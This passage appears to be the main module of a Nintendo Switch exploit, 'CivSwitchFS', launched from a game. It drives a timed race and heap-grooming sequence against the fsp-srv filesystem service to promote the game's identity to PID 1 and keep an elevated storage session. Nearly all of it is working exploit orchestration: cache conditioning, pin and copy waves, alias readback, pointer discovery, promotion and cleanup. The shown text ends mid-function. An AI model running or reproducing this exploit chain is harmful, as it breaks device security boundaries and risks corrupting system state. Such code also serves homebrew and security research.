/*
 * Promote the game's fsp-srv identity to PID 1, prove that User content storage
 * opens, and keep the promoted session reachable as `globalThis.fspSrv`.
 *
 * README.md covers usage. HOW_IT_WORKS.md walks the exploit itself.
 */

import coreRuntime, {waitMs} from "./core/runtime.mjs";
import {advanceShotPlan, classifyShotVerdict, createFspIdentityConfig, DEFAULT_TRIGGER_DELAY_NS,
    nextShotStreak, planAimLadder,
    deriveMarkerOffset, LOG_RELAY_HOST, LOG_RELAY_PORT, planSafeShots,
    planShotComposition, resolveCacheFloors, resolveTriggerDelay, VERBOSE_LOGGING} from "./core/config.mjs";
import {
    borrowRawThreadScheduling,
    openFspSessions,
    createScratchTree,
    openStorageAndClones,
    openTriggerHandles,
    allocatePacketBuffers,
    buildIpcRequests,
    checkPathPair,
    applyCmifContexts,
    prepareWaveInfrastructure
} from "./core/steps/setup.mjs";
import {
    prepareCandidateStorage,
    prepareDirectAliasState,
    installDirectPin,
    installCacheAlias,
    openPrePinConditioning,
    conditionCacheBeforePin,
    createAliasStatusMessage
} from "./core/steps/alias.mjs";
import {groomContentCache} from "./core/steps/groom.mjs";
import {
    prepareReleaseNeighbors,
    captureReleaseBaseline,
    releaseNeighborsAndFindPointers,
    qualifyAddressPlan
} from "./core/steps/discovery.mjs";
import {
    retireCandidateCacheAndClose,
    cleanupScratchAndHandles,
    runHoleCleanupHandler,
    formatUnsafeState
} from "./core/steps/cleanup.mjs";
import {createFspIdentityHelpers} from "./core/helpers/index.mjs";
import {canSafelyRetryAttempt, isSafeToRestartAfterFailure} from "./core/helpers/safety-verdict.mjs";
import {runPromotionStep} from "./core/steps/promotion.mjs";
import {
    formatAddressResults,
    formatAliasPrefixProbe,
    formatAliasResult,
    formatAliasTiming,
    formatCleanupResult,
    formatCode,
    formatDrainSummary,
    formatFailureSuffix,
    formatGroomMessage,
    formatPromotionResult,
    formatRetirementResult,
    formatStorageReadProtocol,
    formatAttemptStateLine,
    formatRegimeLine,
    formatHeapCounter,
    formatOpenFootprint,
    heapCounterAt
} from "./core/log-format.mjs";
import {
    setVerboseLogging,
    isVerboseLogging,
    log,
    verboseLog
} from "./core/logger.mjs";
import {
    clearVisualLog,
    installRunInputControls,
    installLoaderLogPatch
} from "./core/visuals.mjs";

const {
    TICK_CALIBRATION_KEEP_WITHIN,
    beginAllocationTracking,
    calibrateSystemTickFrequency,
    checkWindow,
    endAllocationTracking,
    extractRoleTimings,
    formatTickHz,
    freeTrackedAllocations,
    readAllocationCounters,
} = coreRuntime;

const BASE_ATTEMPTS = 5;
/*
 * Diagnostic runs stop before PID promotion, so they never prove the exploit. Six attempts
 * provide a small sample for checking repeatability of the selected stopping stage; a
 * calibration run overrides the count through BENCH_ATTEMPT_LIMIT.
 */
const BENCH_MODE_ATTEMPT_LIMIT = 6;
const RETRY_PAUSE_MS = 100;

// ----- Entry point -----

export async function run() {
    installLoaderLogPatch();

    let logRelay = null;
    let previousLog = null;

    /*
     * The build injects the PC address when the run passes `--relay <pc-ip>`; the config value
     * is the fallback for a bundle built without one. A host is the whole switch, so nothing
     * separate can enable a relay that has no address to send to.
     */
    const relayHost = globalThis.__CIVSWITCHFS_RELAY_HOST__ || LOG_RELAY_HOST;
    const relayPort = globalThis.__CIVSWITCHFS_RELAY_PORT__ || LOG_RELAY_PORT;

    if (relayHost) {
        logRelay = openLogRelay(relayHost, relayPort);

        if (logRelay) {
            sendLogRelay(logRelay, "[relay] connected");

            previousLog = globalThis.log;
            const relayLog = function (...args) {
                sendLogRelay(logRelay, String(args[0]));
                return previousLog.apply(this, args);
            };
            relayLog.clear = previousLog.clear;
            globalThis.log = relayLog;
        }
    }

    const defaultTimingConfig = createFspIdentityConfig();
    const benchMode = defaultTimingConfig.BENCH_STOP_AFTER !== "off";

    if (benchMode) {
        await clearVisualLog();
    }

    const previousVerboseLogging = setVerboseLogging(VERBOSE_LOGGING || benchMode || logRelay !== null ||
    globalThis.__CIVSWITCHFS_FORCE_VERBOSE__ === true);
    const runControl = {
        stopRequested: false,
        stopLogPromise: Promise.resolve(),
        verbosityLogPromise: Promise.resolve(),
        currentAttempt: 0,
        runStartedAt: null,
        /* The pin cost a wave measured, kept across attempts because it is a build property. */
        pinCostReference: null,
        /* The safe shot plan, resolved once per run; null keeps the calibrated aim. */
        shotPlan: null
    };
    let inputControls = null;
    const runTotals = {
        aliasAttempts: 0,
        aliasConfirmed: 0,
        aliasOriginal: 0,
        aliasDisplaced: 0,
        aliasReadbackFailed: 0,
        wavesAttempts: 0,
        wavesPin: 0,
        wavesCopy: 0
    };

    try {
        inputControls = installRunInputControls({
            onToggleVerbose() {
                const enabled = !isVerboseLogging();
                setVerboseLogging(enabled);
                let message;

                if (enabled) {
                    message = "Verbose logging enabled (controller Y switches to normal).";
                } else {
                    message = "Normal logging enabled.";
                }

                queueVerbosityMessage(runControl, message);
            },
            onStop() {
                if (runControl.stopRequested) {
                    return;
                }

                runControl.stopRequested = true;
                runControl.stopLogPromise = log("B/cancel pressed: stop requested. The current wave, if any, will finish; no further waves or attempts will launch.")
                    .catch(() => {});
            }
        });

        await log("==========================\n" +
            "CivSwitchFS (reworked) by Nerisma\n" +
            "Thanks to Slapah, Pepsipu, Kurumuz and Alula\n" +
            "==========================");
        await log("Waiting 1 second for the game to stabilize...");
        await waitMs(1000);

        let loggingModeMessage;

        if (isVerboseLogging()) {
            loggingModeMessage = "Verbose logging is on (controller Y toggles the mode).";
        } else {
            loggingModeMessage = "Normal logging is on (controller Y enables verbose summaries).";
        }

        await log(loggingModeMessage);

        /*
         * Measure the tick rate before any wave, because every span the gates compare is
         * converted with it. Two lines of log and 30 ms of sleep buy a build-independent
         * definition of "300 microseconds".
         */
        await log(formatTickCalibration(calibrateSystemTickFrequency()));

        for (const contextLine of formatRunContext(defaultTimingConfig)) {
            await log(contextLine);
        }

        await runAttemptLoop({defaultTimingConfig, runControl, runTotals});
    } catch (error) {
        await log("Unexpected error. Checking cleanup status.");
        await verboseLog("Workflow error: " + String(error?.message || error));
    } finally {
        await waitMs(0);
        try {
            await runControl.verbosityLogPromise;

            if (runControl.stopRequested) {
                await runControl.stopLogPromise;
            }
        } finally {
            inputControls?.clearRunActions?.();
            inputControls?.dispose?.();
            setVerboseLogging(previousVerboseLogging);

            if (previousLog) {
                globalThis.log = previousLog;
            }

            closeLogRelay(logRelay);
            try {
                if (benchMode) {
                    let finalSummary;

                    finalSummary = formatDirectAliasSummary(runTotals);

                    if (finalSummary) {
                        await log(finalSummary);
                        await log("Log display done");
                    }
                }
            } catch (error) {
                try {
                    await log("Could not display the final summary: " +
                        String(error?.message || error));
                } catch {}
            }
        }
    }
}

// ----- Attempt retry loop -----

/** Run attempts until one succeeds, the state turns unsafe, the user stops the run, or the retry limit is reached. */
async function runAttemptLoop({defaultTimingConfig, runControl, runTotals}) {
    const benchMode = defaultTimingConfig.BENCH_STOP_AFTER !== "off";
    const benchLimit = Number.isInteger(defaultTimingConfig.BENCH_ATTEMPT_LIMIT) &&
        defaultTimingConfig.BENCH_ATTEMPT_LIMIT > 0
        ? defaultTimingConfig.BENCH_ATTEMPT_LIMIT : BENCH_MODE_ATTEMPT_LIMIT;
    const attemptLimit = benchMode ? benchLimit : BASE_ATTEMPTS;

    let consecutiveReadbackFailures = 0;

    await log("Using the built-in race timing schedule.");

    for (let attempt = 1; attempt <= attemptLimit; attempt++) {
        if (runControl.stopRequested) {
            return;
        }

        if (runControl.runStartedAt === null) {
            runControl.runStartedAt = Date.now();
        }

        await log("======== ATTEMPT " + attempt + " ========");

        if (defaultTimingConfig.CACHE_FLOOR_SCHEDULE.length) {
            const attemptFloors = resolveCacheFloors(defaultTimingConfig.CACHE_FLOOR_SCHEDULE,
                                                     attempt,
                                                     defaultTimingConfig.WINDOW_MINIMUM_CACHE_HELD,
                                                     defaultTimingConfig.FIELD_MINIMUM_CACHE_HELD,
                                                     defaultTimingConfig.CACHE_FLOOR_CLAMP_LAST === true);

            await log("Cache floors: window=0x" + attemptFloors.window.toString(16) +
                " · field=0x" + attemptFloors.field.toString(16));
        }

        if (runControl.stopRequested) {
            return;
        }

        runControl.currentAttempt = attempt;
        const result = await runTrackedAttempt(runControl);
        accumulateRunTotals(runTotals, result);

        if (runControl.stopRequested || result.stoppedByUser) {
            await logSafeRestartStatus(result);
            return;
        }

        if (result.permissionProven) {
            if (result.promotionRestored && result.safeToRetry) {
                await log("Attempt complete.");
            }

            await logSafeRestartStatus(result);
            return;
        }

        if (!result.safeToRetry) {
            return;
        }

        /*
         * The safe shot plan decides here, before the readback-failure accounting: a rung is
         * safe on its own, so the plan only moves on after a verdict that proved the array
         * intact, and it stops on anything else. A damaged array must never be followed by a
         * longer aim, which is the whole reason the plan exists.
         */
        const shotDecision = decideNextShot(runControl, result);

        if (shotDecision?.action === "abort" || shotDecision?.action === "stop") {
            await log(shotDecision.message);
            await logSafeRestartStatus(result);
            return;
        }

        if (shotDecision?.action === "advance" || shotDecision?.action === "hold") {
            await log(shotDecision.message);
        }

        /*
         * A displaced readback is the one proof that the aim was longer than the distance: the
         * marker landed inside the array and the corridor already rewrote its first bytes. The
         * next attempt would aim the same longer shot into a corrupted slab, so the run stops
         * here instead of adding damage to a heap that is no longer the calibrated one.
         */
        if (result.aliasReadbackState === "displaced" &&
            defaultTimingConfig.STOP_ON_DISPLACED_READBACK === true) {
            await log("The readback found the marker inside the descriptor array: this aim was longer than the distance, so the copy already rewrote the array. Stopping instead of shooting the same shot again.");
            await log("State is safe to restart, but the heap is no longer the calibrated one: reboot the console hard (hold power 15 seconds) before the next run.");
            await logSafeRestartStatus(result);
            return;
        }

        if (result.aliasReadbackState === "original" ||
            result.aliasReadbackState === "displaced") {
            consecutiveReadbackFailures++;
        } else if (result.aliasReadbackState === "aliased") {
            consecutiveReadbackFailures = 0;
        }

        /*
         * A non-positive limit disarms the stop. A calibration sweep is made of expected
         * misses, so stopping on them would end the run before its last aims. The control
         * attempt is the stop that replaces it: one reference that has to alias.
         */
        const abortAfter = defaultTimingConfig.READBACK_FAILURE_ABORT_ATTEMPTS;
        const abortArmed = Number.isInteger(abortAfter) && abortAfter > 0;
        const controlAttempt = defaultTimingConfig.CONTROL_ATTEMPT;
        const controlArmed = Number.isInteger(controlAttempt) && controlAttempt > 0;

        if (controlArmed && attempt === controlAttempt && result.aliasReadbackState !== "aliased") {
            await log("The control attempt did not alias: " + attempt + " ran marker 0x" +
                Number(result.markerOffset ?? 0).toString(16) + " at the neutral dose and read back " +
                (result.aliasReadbackState || "no readback") + ".");
            await log("The session's heap is not the one the calibration was made in, so no later " +
                "aim can be read against it. Reboot the console hard (hold power 15 seconds) and rerun.");
            return;
        }

        if (abortArmed && consecutiveReadbackFailures >= abortAfter) {
            await log("The alias readback found no usable alias on " + consecutiveReadbackFailures +
                " consecutive attempts; stopping instead of writing more waves.");
            await log("State is safe to restart, but the heap is not fresh: reboot the console hard (hold power 15 seconds) before the next run.");
            return;
        }

        if (attempt === attemptLimit) {
            await log(formatRetryLimitSummary(attempt));
            await logSafeRestartStatus(result);
            return;
        }

        await waitMs(RETRY_PAUSE_MS);
    }
}

function accumulateRunTotals(runTotals, result) {
    if (result.aliasAttempted) {
        runTotals.aliasAttempts++;
    }

    if (result.aliasReadbackState === "aliased") {
        runTotals.aliasConfirmed++;
    } else if (result.aliasReadbackState === "original") {
        runTotals.aliasOriginal++;
    } else if (result.aliasReadbackState === "displaced") {
        runTotals.aliasDisplaced++;
    } else if (result.aliasReadbackState) {
        runTotals.aliasReadbackFailed++;
    }

    if (result.pinWaves || result.copyWaves) {
        runTotals.wavesAttempts++;
        /* `pinWaves` is the whole setup phase: pin creation plus the warm-up waves. */
        runTotals.wavesPin += result.pinWaves || 0;
        runTotals.wavesCopy += result.copyWaves || 0;
    }
}

// ----- Attempt execution -----

async function runTrackedAttempt(runControl = null) {
    coreRuntime.resetStorageReadProtocol();

    const attemptState = createAttemptState();

    const tracker = beginAllocationTracking();

    if (!tracker) {
        await log("Could not start an attempt. Stopping.");
        return attemptState;
    }

    let trackingEnded = false;
    let executionError = null;

    try {
        await runPayload(attemptState, runControl);
    } catch (error) {
        let errorName = "";

        if (error?.name && error.name !== "Error") {
            errorName = error.name + ": ";
        }

        executionError = errorName + String(error?.message || error);
        await log("Attempt failed: " + executionError + "; checking cleanup.");
        await verboseLog("Attempt error: " + executionError);
    } finally {
        try {
            await beginCleanupLog(attemptState);
            await runHoleCleanupHandler(attemptState);
        } catch (error) {
            executionError = executionError ||
                "independent /hole cleanup threw: " +
                String(error?.message || error);
            await verboseLog("Cleanup error: " + executionError);
        } finally {
            trackingEnded = endAllocationTracking(tracker);
        }
    }

    const nativeMemory = releaseTrackedAttemptMemory(attemptState, tracker, trackingEnded);
    attemptState.safeToRetry = canSafelyRetryAttempt(attemptState, trackingEnded, nativeMemory);

    const attemptStatusMessage = createAttemptStatusMessage(attemptState, executionError, trackingEnded);

    if (attemptStatusMessage) {
        await log(attemptStatusMessage);
    }

    await log(formatAttemptStateLine(attemptState, runControl?.currentAttempt));
    await log(formatRegimeLine(attemptState));
    await log(formatStorageReadProtocol(coreRuntime.STORAGE_READ_PROTOCOL));

    // A retained promotion keeps its endpoint active on purpose.
    if (!attemptState.promotionRetained &&
        attemptState.retainedEndpointActive &&
        !attemptState.cacheRetirementVerified) {
        await log(formatUnsafeState("Retained endpoint is active and cache retirement failed."));
    }

    if (executionError) {
        await verboseLog("Attempt ended after an error; retry checks are incomplete.");
    }

    const completedWithCleanSession = Boolean(!executionError &&
        attemptState.permissionProven &&
        attemptState.promotionRetained &&
        attemptState.lightCleanupVerified &&
        attemptState.holeCleanupVerified &&
        trackingEnded);

    if (completedWithCleanSession) {
        await clearVisualLog();
        const elapsedSeconds = ((Date.now() - runControl?.runStartedAt) / 1000).toFixed(1);
        await log("You just Civ Sevened your machine in " + elapsedSeconds + " s, congrats!");
        await log("Cleanup verified: the god fsp-srv handle and its storage remain.");
    }

    return attemptState;
}

// ----- Single attempt pipeline -----

/**
 * Run one attempt in the production order: FSP resources and workers, direct
 * pin qualification, candidate storage, cache alias, discovery and PID 1 promotion.
 *
 * Every phase shares one `ctx`, which carries each handle and endpoint forward
 * and records how much cleanup the attempt already owes when a phase gives up.
 */
async function runPayload(attemptState, runControl = null) {
    const shotPlan = resolveShotPlan(runControl);
    const shot = currentShot(shotPlan);
    const config = createFspIdentityConfig({shot, attempt: runControl?.currentAttempt || 1});
    const cacheFloors = resolveCacheFloors(config.CACHE_FLOOR_SCHEDULE,
                                           runControl?.currentAttempt,
                                           config.WINDOW_MINIMUM_CACHE_HELD,
                                           config.FIELD_MINIMUM_CACHE_HELD,
                                           config.CACHE_FLOOR_CLAMP_LAST === true);

    /*
     * Both floors, not just the field one: `checkWindow` tests its own floor before the
     * copy acceptance runs, so a low field floor alone would never see the 0x690 waves.
     */
    config.WINDOW_MINIMUM_CACHE_HELD = cacheFloors.window;
    config.FIELD_MINIMUM_CACHE_HELD = cacheFloors.field;

    if (!Number.isSafeInteger(attemptState.markerOffset)) {
        attemptState.markerOffset = resolveMarkerOffset(config, runControl?.currentAttempt);
    }

    attemptState.shotRung = shot ? {index: shotPlan.index, total: shotPlan.shots.length,
        runPages: shot.runPages, guardCount: shot.guardCount, guardRoles: shot.guardRoles,
        payloadBytes: shot.payloadBytes, aim: shot.aim} : null;

    if (shot) {
        await log(formatShotRung(shot, shotPlan));
    }

    config.DRAIN_MAX_OPENS = resolveDrainOpens(config, runControl?.currentAttempt);

    /*
     * A pin cost an earlier attempt measured is a build property, so it carries over: the
     * second attempt does not have to re-learn what the first one proved.
     */
    const learnedPinCost = Number(runControl?.pinCostReference);

    if (Number.isSafeInteger(learnedPinCost) && learnedPinCost > 0) {
        config.PINNING_ALLOCATION_BYTES = learnedPinCost;
        config.PINNING_COST_LOCKED = true;
    }

    /*
     * The trigger delay is resolved once per attempt because that is when the plans are built:
     * `buildPlans` bakes the value into the worker's steps, so it cannot change mid-attempt.
     */
    config.TRIGGER_DELAY_NS = resolveTriggerDelay(config.TRIGGER_DELAY_SCHEDULE,
                                                  runControl?.currentAttempt,
                                                  DEFAULT_TRIGGER_DELAY_NS);
    attemptState.triggerDelayUs = Math.round(config.TRIGGER_DELAY_NS / 1000);
    await log("Trigger delay: " + attemptState.triggerDelayUs + "µs after the guard signal.");

    const helpers = createFspIdentityHelpers({
        optimizeRootCandidateScan: true,
        collectRootScanTiming: true
    });

    if (typeof checkWindow !== "function" ||
        typeof extractRoleTimings !== "function") {
        await log("Timing support is unavailable. Stopping.");
        return;
    }

    const ctx = createAttemptContext({attemptState, config, helpers, runControl});
    const resources = await prepareFileSystemResources(ctx);

    if (!resources.ok) {
        return;
    }

    try {
        await runGuardedPhases(ctx);
    } finally {
        if (!ctx.cleanupAttempted) {
            await stopWithCleanup(ctx, {
                reason: "Workflow exited before its planned cleanup; attempting guarded cleanup.",
                workerStateSafe: ctx.workerStateSafe,
                domainSession: ctx.handles.domainSession || null
            });
        }
    }
}

/**
 * The phases that allocate workers and buffers. Each returns true to keep the
 * pipeline running, or false after cleaning up whatever it had already done.
 */
async function runGuardedPhases(ctx) {
    if (!await openStorageAndWorkers(ctx)) {
        return;
    }

    const prePinResult = await openPrePinConditioning({
        config: ctx.config,
        pktBuf: ctx.pktBuf,
        rootSession: ctx.handles.rootSession
    });

    if (!prePinResult.ok) {
        await log("Pre-pin conditioning failed.");
        return;
    }

    ctx.handles.prePinGroups = prePinResult.groups || [];

    if (!await applyPrePinCacheConditioning(ctx)) {
        return;
    }

    if (!await prepareDirectPinPhase(ctx)) {
        return;
    }

    if (!await prepareCandidatePhase(ctx)) {
        return;
    }

    if (!await installAliasPhase(ctx, ctx.directAliasState)) {
        return;
    }

    if (shouldStopAfterAlias(ctx.config)) {
        await log(formatBenchWaveSummary(ctx));
        await stopWithCleanup(ctx, {
            reason: "Bench stop after the cache alias; skipping the memory search, address qualification and promotion.",
            candidateCacheNeedsRetirement:
                Boolean(ctx.alias?.candidateCacheNeedsRetirement),
            workerStateSafe: ctx.addressCopy?.workerStateSafe === true
        });
        return;
    }

    if (!await runPointerSearchPhase(ctx)) {
        return;
    }

    if (!await qualifyAddressPhase(ctx)) {
        return;
    }

    if (!await promotePidOne(ctx)) {
        return;
    }

    await retireAndRunFinalCleanup(ctx);
}

// ----- Pipeline phases -----

/** Stop a diagnostic bench after the direct alias readback, before memory discovery. */
function shouldStopAfterAlias(config) {
    return config.BENCH_STOP_AFTER === "alias";
}

/** Report what each stage cost in waves, so one bench run answers the distribution question. */
function formatBenchWaveSummary(ctx) {
    const totalWaves = ctx.alias?.wavesJoined || 0;
    const readback = ctx.attemptState?.aliasReadbackState || "not-reached";
    const landingSlot = ctx.attemptState?.aliasLandingSlot;

    return "BENCH WAVES: alias=" + totalWaves +
        " copy=" + (ctx.alias?.copyWavesTotal || 0) +
        " total=" + totalWaves +
        "; copy-steps=" + (ctx.alias?.copyStepsCompleted || 0) +
        "; alias-readback=" + readback +
        (Number.isInteger(landingSlot) ? " slot=" + landingSlot : "") + ".";
}

/**
 * S1 to S3 plus the heap baseline: everything an attempt needs before any worker
 * exists. Most failures here return `{ok: false}` and let the caller finish the
 * attempt. The one path that opened a session without cleanup access closes the
 * handles it holds first.
 */
async function prepareFileSystemResources(ctx) {
    const {attemptState, config, helpers} = ctx;

    await log("Preparing file-system access and save data...");

    const schedulingResult = await borrowRawThreadScheduling();

    if (!schedulingResult?.ok) {
        await log("Could not prepare worker scheduling.");
        await verboseLog(formatFailureSuffix(schedulingResult));
        return {ok: false};
    }

    ctx.rawScheduling = schedulingResult.rawScheduling;

    const sessionSetup = await openFspSessions({helpers});

    if (!sessionSetup?.ok) {
        await log("Could not open the required file systems.");
        await verboseLog(formatFailureSuffix(sessionSetup));
        return {ok: false};
    }

    const sessionHandles = {...sessionSetup.handles,
        preserveTemporaryHandleForCleanup: true};

    Object.assign(ctx.handles, sessionHandles);
    ctx.pktBuf = sessionSetup.pktBuf;
    attemptState.holeCleanupHandle = ctx.handles.temporaryHandle || 0;

    if (!attemptState.holeCleanupHandle) {
        await log("Cleanup access is unavailable. Stopping safely.");
        await beginCleanupLog(attemptState);
        helpers.cleanup(ctx.handles);
        return {ok: false};
    }

    ctx.heapBaseline = readAllocationCounters(ctx.handles.rootSession, ctx.pktBuf);
    ctx.attemptState.baselineVector = ctx.heapBaseline;
    await logHeapBaseline(ctx.heapBaseline);

    const scratch = await createScratchTree({
        config, helpers,
        savedHandle: ctx.handles.savedHandle,
        temporaryHandle: ctx.handles.temporaryHandle,
        handleResources: ctx.handles
    });

    if (!scratch?.ok) {
        await log("Could not prepare temporary save data.");
        await verboseLog(formatFailureSuffix(scratch));
        return {ok: false};
    }

    ctx.scratch = scratch;
    return {ok: true};
}

/**
 * S4 to S10: storage handles, IPC packets and the wave infrastructure. This is
 * also the exploit's allocation order, so moving one call changes the heap shape
 * the race depends on.
 */
async function openStorageAndWorkers(ctx) {
    const {config, helpers, handles, scratch} = ctx;

    /*
     * A guard borrowed from a path slot needs its own save clone: those slots hold root
     * clones, and a rename there is refused before it reaches the save directory.
     */
    const borrowedGuards = (config.GUARD_ROLES || [])
        .filter(role => role >= 2 && role <= 5).length;
    const storageSetup = await openStorageAndClones({
        helpers, SCRATCH_DIR: scratch.SCRATCH_DIR,
        pktBuf: ctx.pktBuf,
        rootSession: handles.rootSession,
        savedHandle: handles.savedHandle,
        handleResources: handles,
        extraSaveClones: borrowedGuards
    });

    if (!storageSetup?.ok) {
        ctx.cleanupAttempted = true;
        await log("Could not prepare storage access.");
        await verboseLog(formatFailureSuffix(storageSetup));
        return false;
    }

    Object.assign(handles, storageSetup);

    const triggerSetup = await openTriggerHandles({
        helpers, SCRATCH_DIR: scratch.SCRATCH_DIR,
        savedHandle: handles.savedHandle,
        temporaryHandle: handles.temporaryHandle,
        handleResources: handles
    });

    if (!triggerSetup?.ok) {
        ctx.cleanupAttempted = true;
        await log("Could not prepare file handles.");
        await verboseLog(formatFailureSuffix(triggerSetup));
        return false;
    }

    Object.assign(handles, triggerSetup);

    await log("File-system access and save data are ready.");
    await log("Preparing workers...");

    const buffers = allocatePacketBuffers({
        SCRATCH_DIR: scratch.SCRATCH_DIR,
        canaryPath: scratch.canaryPath
    });

    if (!buffers?.ok) {
        await log("Could not prepare worker buffers.");
        return false;
    }

    ctx.buffers = buffers;
    ctx.renamePathBuffers = {
        fillerSource: {address: buffers.fillerBuf0, size: 16,
            expected: buffers.fillerSrc},
        fillerDestination: {address: buffers.fillerBuf1, size: 0x7F0,
            expected: buffers.fillerDst},
        guardSource: {address: buffers.guardBuf0, size: 0x301,
            expected: buffers.guardPath},
        guardDestination: {address: buffers.guardBuf1, size: 0x301,
            expected: buffers.guardPathC}
    };

    const packets = buildIpcRequests({
        config,
        canaryBufMem: buffers.canaryBufMem,
        canaryPath: scratch.canaryPath,
        fillerBuf0: buffers.fillerBuf0,
        fillerBuf1: buffers.fillerBuf1,
        fragmentBufs: buffers.fragmentBufs,
        guardBuf0: buffers.guardBuf0,
        guardBuf1: buffers.guardBuf1,
        triggerBuf: buffers.triggerBuf
    });

    if (!packets?.ok) {
        await log("Could not prepare worker requests.");
        return false;
    }

    ctx.packets = packets;

    const pathPair = await checkPathPair({
        config, helpers, SCRATCH_DIR: scratch.SCRATCH_DIR,
        fillerDst: buffers.fillerDst, fillerSrc: buffers.fillerSrc,
        guardPath: buffers.guardPath, guardPathC: buffers.guardPathC,
        pktBuf: ctx.pktBuf,
        rootSession: handles.rootSession,
        savedHandle: handles.savedHandle,
        handleResources: handles
    });

    if (!pathPair?.ok) {
        ctx.cleanupAttempted = true;
        await log("Could not prepare auxiliary storage.");
        await verboseLog(formatFailureSuffix(pathPair));
        return false;
    }

    Object.assign(handles, pathPair);

    const cmifSetup = applyCmifContexts({
        REQ: packets.REQ, clearPkt: packets.clearPkt,
        pinPkt: packets.pinPkt, prePkt: packets.prePkt
    });

    if (!cmifSetup?.ok) {
        await log("Could not prepare worker requests.");
        return false;
    }

    const waveInfrastructure = await prepareWaveInfrastructure({
        config, helpers, REQ: packets.REQ,
        clearPkt: packets.clearPkt, pinPkt: packets.pinPkt,
        prePkt: packets.prePkt, rootClones: handles.rootClones,
        saveClones: handles.saveClones,
        rootSession: handles.rootSession,
        storageHandle: handles.storageHandle,
        triggerBuf: buffers.triggerBuf,
        triggerHandle: handles.triggerHandle
    });

    if (!waveInfrastructure?.ok) {
        await log("Could not start the workers.");
        return false;
    }

    ctx.waves = waveInfrastructure;
    await log("Workers are ready.");
    return true;
}

/** S13: open the candidate storage and read it back before a single copy wave runs. */
async function prepareCandidatePhase(ctx) {
    const {config, handles} = ctx;

    await log("Preparing candidate storage...");

    const candidateReady = true;
    const workerStateSafe = ctx.workerStateSafe === true;

    if (candidateReady && workerStateSafe && config.GROOM_FILL_BLOCKS > 0) {
        const groom = await groomContentCache({
            config, pktBuf: ctx.pktBuf, rootSession: handles.rootSession
        });
        const groomMessage = formatGroomMessage(groom);

        if (groomMessage) {
            await verboseLog(groomMessage);
        }
    }

    const candidate = await prepareCandidateStorage({
        config, helpers: ctx.helpers,
        candidateReady,
        pktBuf: ctx.pktBuf,
        rootSession: handles.rootSession,
        storageHandle: handles.storageHandle,
        handleResources: handles,
        onDrainSummary: result => log(formatDrainSummary(result)),
        workerStateSafe
    });

    ctx.candidate = candidate;

    /*
     * Both traces were read to print the verbose OPEN lines; keeping them costs no IPC and
     * lets the regime line report what the two opens did to the pool in one place.
     */
    ctx.attemptState.candidateOpenCounters = candidate?.openCounters || null;
    ctx.attemptState.baselinesOpenCounters = candidate?.baselinesCounters || null;

    await log(createCandidateStorageMessage(candidate));
    await verboseLog("Candidate storage: " +
        (candidate?.failureReason || "verified") + " · allocation=" +
        formatHeapDelta(candidate?.allocationCost ?? null));

    if (candidate?.openCounters) {
        await verboseLog("OPEN: label=candidate" +
            formatOpenFootprint(candidate.openCounters.before, candidate.openCounters.after));
    }

    if (candidate?.baselinesCounters) {
        await verboseLog("OPEN: label=readback-baselines" +
            formatOpenFootprint(candidate.baselinesCounters.before, candidate.baselinesCounters.after));
    }

    handles.candidateHandle = candidate?.candidateHandle || 0;

    if (!isCandidateStorageSetupUnqualified(candidate)) {
        return true;
    }

    await stopWithCleanup(ctx, {
        reason: "Candidate storage is not fully qualified; skipping cache alias and later phases.",
        workerStateSafe
    });
    return false;
}

/**
 * Spend the attempt's cache-conditioning reads before the pin runs.
 *
 * Placed between the pre-pin reservation groups and the pin so the pin, the candidate and
 * every copy wave see the reduced free pool. The blocks stay held through the alias
 * readback because the storage handle is only closed during cleanup.
 *
 * @param {object} ctx Attempt context.
 * @returns {Promise<boolean>} Always true: a refused or failed condition is logged, not fatal.
 */
async function applyPrePinCacheConditioning(ctx) {
    const target = resolveConditionTarget(ctx.config, ctx.runControl?.currentAttempt);

    if (target === null) {
        return true;
    }

    const result = conditionCacheBeforePin({
        config: ctx.config,
        pktBuf: ctx.pktBuf,
        readBuf: allocPage(0x1000),
        rootSession: ctx.handles.rootSession,
        storageHandle: ctx.handles.storageHandle,
        target
    });

    if (result.skipped === "already-at-target") {
        await log("PRE-PIN CACHE: target " + formatHeapCounter(target) + " needs no read; the " +
            "pool holds " + result.freeBlocks + " blocks and the later phases reserve " + result.reserve + ".");
        return true;
    }

    if (result.skipped) {
        await log("PRE-PIN CACHE: conditioning skipped after " + result.applied +
            " reads (" + result.skipped + ").");
        return true;
    }

    const landing = result.stateBefore - result.applied * ctx.config.CACHE_BLOCK_BYTES -
        result.reserve * ctx.config.CACHE_BLOCK_BYTES;

    await log("PRE-PIN CACHE: " + result.applied + " blocks held · state=" +
        formatHeapCounter(result.stateBefore) + "→" + formatHeapCounter(result.stateAfter) +
        " · target=" + formatHeapCounter(target) + " landing≈" + formatHeapCounter(landing));

    if (result.capped) {
        await log("PRE-PIN CACHE: target " + formatHeapCounter(target) + " needs " + result.wanted +
            " blocks and one handle carries " + ctx.config.CONDITION_MAX_BLOCKS_PER_STORAGE +
            "; the readback will land above the target.");
    }

    return true;
}

/**
 * The candidate cache entry must be allocated after the qualified pin. This phase
 * creates the pin first; the candidate phase follows, and the copy waves reuse it.
 */
async function prepareDirectPinPhase(ctx) {
    const directState = prepareDirectAliasState(ctx.config);

    ctx.directAliasState = directState;
    ctx.addressCopy = buildAddressCopy(ctx, directState);

    await log("Creating the pin before the candidate storage...");

    const pin = await installDirectPin({
        config: ctx.config,
        helpers: ctx.helpers,
        copy: ctx.addressCopy,
        dirtyWriteBuf: directState.dirtyWriteBuf,
        dirtyWritePkt: directState.dirtyWritePkt,
        warmupWaves: resolveWarmupWaves(ctx.config, ctx.runControl?.currentAttempt),
        shouldStop: () => ctx.runControl?.stopRequested === true,
        onPinHandle: pinHandle => {
            directState.pinHandle = pinHandle || 0;
            ctx.handles.pinHandle = directState.pinHandle;
        }
    });

    directState.pinHandle = pin.pinHandle || 0;
    ctx.handles.pinHandle = directState.pinHandle;
    directState.pinFirstWaveQualified = pin.pinFirstWaveQualified === true;
    directState.wavesJoined = pin.wavesJoined;
    directState.wavesStarted = pin.wavesStarted;
    directState.workerStateSafe = pin.workerStateSafe === true;
    ctx.workerStateSafe = pin.workerStateSafe === true;
    /* The measured pin cost, not the configured one, so the attempt line carries geometry. */
    ctx.attemptState.pinCost = pin.diagnostics?.persistentBytes ?? null;
    ctx.attemptState.pinWaves = pin.waves;
    ctx.attemptState.warmupWaves = pin.warmupWaves || 0;
    /* Kept for the regime line: the pool level that enters the copy phase. */
    ctx.attemptState.pinStateAfter = pin.stateAfter || null;

    if (pin.diagnostics?.learned === true &&
        Number.isSafeInteger(pin.diagnostics.persistentBytes) &&
        ctx.runControl) {
